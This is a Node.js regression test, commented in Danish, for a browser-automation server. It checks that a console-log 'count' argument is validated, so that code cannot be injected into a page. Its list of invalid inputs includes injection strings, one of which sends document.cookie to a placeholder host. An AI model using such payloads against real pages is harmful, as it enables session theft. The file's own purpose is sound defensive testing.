/**
 * 1.36.1 (gennemgang af 1bc67db0): browser_console_logs - `count` tjekkes i serveren, før noget sendes.
 *
 * MAALT i koden: serveren sendte `count` videre uden typetjek, og udvidelsen (extension/background.js, case 'console_logs') sætter det ind i
 * JavaScript, der køres i siden: `window.__mcpConsoleLogs.slice(-${count})`. En streng som "1);alert(1);//" er dermed kode. Serveren
 * tager nu kun et helt tal fra 1 til 200 (siden gemmer højst 200 beskeder; værktøjets standard er 50, når count mangler) og afviser alt
 * andet med en fast tekst og sent:false - uden at gentage værdien.
 *
 * Proven starter den AEGTE server med en falsk udvidelse, der optager, hvad den får. En afvisning er bevist ved, at INTET når udvidelsen.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { startServer, nytHjem } from './hjaelp/aegte-server.mjs';
import { FalskUdvidelse, venteTil } from './hjaelp/falsk-udvidelse.mjs';

const INSTANS = '0123456789abcdef';
const FAST_TEKST = 'count must be a whole number from 1 to 200 (default 50). Nothing was sent.';

/** En server og en falsk (gammel, uden parring) udvidelse, der svarer {logs: []} på console_logs. */
async function medServer(brug) {
  const s = await startServer({ hjem: nytHjem() });
  const { port, foerste } = await s.bind();
  const u = await new FalskUdvidelse({ port, auto: false, instans: INSTANS }).forbind();
  u.ws.on('message', (d) => { const m = JSON.parse(String(d)); if (m.method) u.send({ id: m.id, result: m.method === 'console_logs' ? { logs: [] } : { tabs: [], session: 'Claude 1' } }); });
  u.send({ type: 'hello', extensionId: u.id, version: '1.34.0', name: null, instance: INSTANS, profile: null });
  await venteTil(() => s.log().includes('Chrome extension connected'));
  await foerste;
  try { return await brug(s, u); } finally { await s.stop(); u.luk(); }
}
const sendt = (u) => u.kommandoer.filter((k) => k.method === 'console_logs');

// Hver værdi, et skema med «number» ikke lader gennem: en streng med kode, tal som tekst, ikke-hele tal, uden for 1..200, og alt, der ikke er et tal.
// (NaN og Infinity bliver til null på vejen gennem JSON, og null er også på listen.)
const UGYLDIGE = [
  '1);alert(1);//', '1); fetch("https://x.test/?c="+document.cookie); (1', '5', ' 5', '', '0x10', '1e2', 'abc',
  -1, 0, 0.5, 1.5, 50.0001, 201, 1000, 1e9, 1e21, Number.MAX_SAFE_INTEGER,
  null, true, false, [], [5], { toString: 'x' }, {},
];

test('en count, der ikke er et helt tal fra 1 til 200, afvises med en fast tekst, og intet når udvidelsen', { timeout: 180000 }, async () => {
  await medServer(async (s, u) => {
    const tekster = new Set();
    for (const c of UGYLDIGE) {
      const r = await s.kald('browser_console_logs', { count: c });
      assert.equal(r.isError, true, `count ${JSON.stringify(c)} blev ikke afvist: ${r.tekst.slice(0, 200)}`);
      assert.equal(r.json?.ok, false, r.tekst);
      assert.equal(r.json?.error, 'invalid-argument', r.tekst);
      assert.equal(r.json?.sent, false, r.tekst);
      assert.equal(r.json?.note, FAST_TEKST, r.tekst);
      tekster.add(r.tekst);
    }
    assert.equal(tekster.size, 1, `afvisningen er ikke fast tekst, den afhænger af værdien: ${[...tekster].map((t) => t.slice(0, 120)).join(' | ')}`);
    // værdien gentages ikke (en streng med kode skal ikke ud i svaret)
    const r = await s.kald('browser_console_logs', { count: '1);alert(1);//' });
    assert.ok(!r.tekst.includes('alert'), 'svaret gentager værdien');
    assert.equal(sendt(u).length, 0, `${sendt(u).length} kald nåede udvidelsen: ${JSON.stringify(sendt(u).map((k) => k.params))}`);
  });
});

test('positiv kontrol: uden count og med et helt tal fra 1 til 200 sendes kaldet videre, uændret', { timeout: 180000 }, async () => {
  await medServer(async (s, u) => {
    const GYLDIGE = [1, 2, 50, 199, 200, 5.0];
    for (const c of GYLDIGE) {
      const r = await s.kald('browser_console_logs', { count: c });
      assert.equal(r.isError, false, `count ${c} blev afvist: ${r.tekst.slice(0, 200)}`);
      assert.deepEqual(r.json, { logs: [] }, r.tekst);
    }
    const uden = await s.kald('browser_console_logs', {});
    assert.equal(uden.isError, false, uden.tekst);
    const udenArgs = await s.kald('browser_console_logs');
    assert.equal(udenArgs.isError, false, udenArgs.tekst);
    const k = sendt(u);
    assert.equal(k.length, GYLDIGE.length + 2, `${k.length} kald nåede udvidelsen`);
    assert.deepEqual(k.slice(0, GYLDIGE.length).map((x) => x.params.count), GYLDIGE.map((c) => c), 'count blev ændret på vejen');
    // uden count sendes ingen count (udvidelsens egen standard, 50, gælder)
    for (const x of k.slice(GYLDIGE.length)) assert.ok(!('count' in (x.params || {})), `en count blev lagt til: ${JSON.stringify(x.params)}`);
    // alt, der nåede udvidelsen, er et helt tal i intervallet eller mangler
    for (const x of k) {
      const c = x.params?.count;
      assert.ok(c === undefined || (Number.isInteger(c) && c >= 1 && c <= 200), `uventet count ${JSON.stringify(c)}`);
    }
  });
});
